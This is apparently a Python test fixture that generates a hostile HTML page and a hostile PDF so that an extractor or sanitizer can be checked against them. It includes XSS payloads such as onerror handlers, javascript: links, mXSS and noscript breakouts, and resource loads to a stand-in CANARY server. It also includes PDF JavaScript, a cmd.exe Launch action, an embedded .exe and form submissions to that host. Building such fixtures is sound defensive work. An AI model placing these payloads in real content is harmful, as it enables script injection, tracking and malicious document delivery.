"""A page that tries everything. CANARY is replaced by the address of a listening server."""

PROSE = ("This is an ordinary paragraph of readable prose, long enough that the extractor keeps it "
         "as the main text of the page and does not discard it as boilerplate. ") * 3

HOSTILE = """<!doctype html><html><head>
<title>&lt;img src=CANARY/title onerror="window.pwned=1"&gt; Hostile</title>
<meta property="og:title" content="&lt;script&gt;window.pwned=1&lt;/script&gt;&lt;img src=CANARY/og onerror=window.pwned=1&gt;">
<meta http-equiv="refresh" content="0;url=CANARY/refresh">
<base href="CANARY/base/">
<link rel="stylesheet" href="CANARY/style.css"><link rel="preload" as="image" href="CANARY/preload">
<link rel="dns-prefetch" href="CANARY/"><link rel="icon" href="CANARY/icon">
<style>@import "CANARY/import"; body{background:url(CANARY/background)}</style>
<script>window.pwned=1; fetch("CANARY/fetch")</script><script src="CANARY/script.js"></script>
</head><body onload="window.pwned=1"><article><h1>Hostile page</h1>
<p>PROSE</p>
<p onclick="window.pwned=1" style="background:url(CANARY/inline)">PROSE <a href="javascript:window.pwned=1">script link</a>
 <a href="data:text/html,&lt;script&gt;window.pwned=1&lt;/script&gt;">data link</a>
 <a href=" java&#10;script:window.pwned=1">split link</a> <a href="file:///C:/Windows/win.ini">file link</a>
 <a href="https://user:secret@example.org/">credentials link</a>
 <a href="https://example.org/good" ping="CANARY/ping" onmouseover="window.pwned=1">good link</a></p>
<p>&lt;img src=CANARY/escaped onerror=window.pwned=1&gt; &lt;/p&gt;&lt;script&gt;window.pwned=1&lt;/script&gt; PROSE</p>
<img src="CANARY/img" srcset="CANARY/srcset 2x" onerror="window.pwned=1"><picture><source srcset="CANARY/picture"></picture>
<svg onload="window.pwned=1"><image href="CANARY/svg"/><script>window.pwned=1</script></svg>
<math><mtext><table><mglyph><style><img src=CANARY/mxss onerror=window.pwned=1></style></mglyph></table></mtext></math>
<noscript><p title="</noscript><img src=CANARY/noscript onerror=window.pwned=1>"></p></noscript>
<iframe src="CANARY/iframe"></iframe><iframe srcdoc="<script>parent.pwned=1</script>"></iframe><object data="CANARY/object"></object>
<embed src="CANARY/embed"><video src="CANARY/video" poster="CANARY/poster" autoplay></video><audio src="CANARY/audio" autoplay></audio>
<form action="CANARY/form"><input autofocus onfocus="window.pwned=1"><button formaction="CANARY/button">Go</button></form>
<ul><li>First item, with <b onclick="window.pwned=1">bold</b> words</li><li>&lt;iframe src=CANARY/li&gt;</li></ul>
<table><tr><td>Cell &lt;img src=CANARY/cell onerror=window.pwned=1&gt;</td><td>Other cell</td></tr></table>
<blockquote>PROSE</blockquote><p>PROSE</p>
</article></body></html>"""


def page(canary):
    return HOSTILE.replace("PROSE", PROSE).replace("CANARY", canary)


def hostile_pdf(canary, link="http://good.test/essay", pages=4):
    """A PDF that tries everything a PDF can: scripts, a form, an attachment, programs to start, and calls to the outside."""
    js = f"app.alert('pwned'); this.submitForm('{canary}/pdf-submit'); app.launchURL('{canary}/pdf-launch');"
    objects = {
        1: f"<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS ({js.replace('(', chr(92) + '(').replace(')', chr(92) + ')')}) >> "
           f"/AA << /WC << /S /URI /URI ({canary}/pdf-close) >> >> /AcroForm << /Fields [20 0 R] /XFA 23 0 R /NeedAppearances true >> "
           "/Names << /JavaScript << /Names [(a) << /S /JavaScript /JS (app.alert\\(1\\)) >>] >> /EmbeddedFiles << /Names [(x.exe) 21 0 R] >> >> >>",
        2: f"<< /Type /Pages /Count {pages} /Kids [{' '.join(f'{100 + 2 * k} 0 R' for k in range(pages))}] >>",
        3: "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
        10: f"<< /Type /Annot /Subtype /Link /Rect [50 700 300 720] /A << /S /URI /URI ({link}) >> >>",
        11: "<< /Type /Annot /Subtype /Link /Rect [50 660 300 680] /Dest [104 0 R /Fit] >>",
        12: f"<< /Type /Annot /Subtype /Link /Rect [50 620 300 640] /A << /S /Launch /F (cmd.exe) >> >>",
        13: "<< /Type /Annot /Subtype /Link /Rect [50 580 300 600] /A << /S /URI /URI (javascript:window.pwned=1) >> >>",
        14: f"<< /Type /Annot /Subtype /Link /Rect [50 540 300 560] /A << /S /GoToR /F << /FS /URL /F ({canary}/pdf-remote) >> /D [0 /Fit] >> >>",
        15: f"<< /Type /Annot /Subtype /Screen /Rect [50 400 300 500] /A << /S /Rendition /R << /S /MR /C << /S /MCD /D << /FS /URL /F ({canary}/pdf-film) >> >> >> >> >>",
        20: f"<< /Type /Annot /Subtype /Widget /FT /Tx /T (field) /V (typed) /Rect [50 300 300 320] /P 100 0 R /AA << /PO << /S /JavaScript /JS (app.alert\\(2\\)) >> "
            f"/Fo << /S /SubmitForm /F ({canary}/pdf-form) >> >> >>",
        21: "<< /Type /Filespec /F (x.exe) /EF << /F 22 0 R >> >>",
        22: "<< /Type /EmbeddedFile /Length 2 >>\nstream\nMZ\nendstream",
        23: f"<< /Length 74 >>\nstream\n<xdp:xdp xmlns:xdp=\"http://ns.adobe.com/xdp/\"><script>1</script></xdp:xdp>\nendstream",
    }
    for k in range(pages):
        lines = [f"Leaf number {k + 1} of a treatise on lanterns", "whose light was kept in cellars and carried up at dusk"] * 3
        text = "BT /F1 18 Tf 50 760 Td 26 TL " + " ".join(f"({line}) Tj T*" for line in lines) + " ET"
        annots = " /Annots [10 0 R 11 0 R 12 0 R 13 0 R 14 0 R 15 0 R 20 0 R]" if k == 0 else ""
        objects[100 + 2 * k] = f"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 3 0 R >> >> /Contents {101 + 2 * k} 0 R{annots} >>"
        objects[101 + 2 * k] = f"<< /Length {len(text)} >>\nstream\n{text}\nendstream"
    out, places = b"%PDF-1.7\n", {}
    for n, body in sorted(objects.items()):
        places[n] = len(out)
        out += f"{n} 0 obj\n{body}\nendobj\n".encode("latin-1")
    start = len(out)
    out += b"xref\n0 1\n0000000000 65535 f \n" + b"".join(f"{n} 1\n{at:010d} 00000 n \n".encode() for n, at in sorted(places.items()))
    return out + f"trailer << /Size {max(objects) + 1} /Root 1 0 R >>\nstartxref\n{start}\n%%EOF".encode()
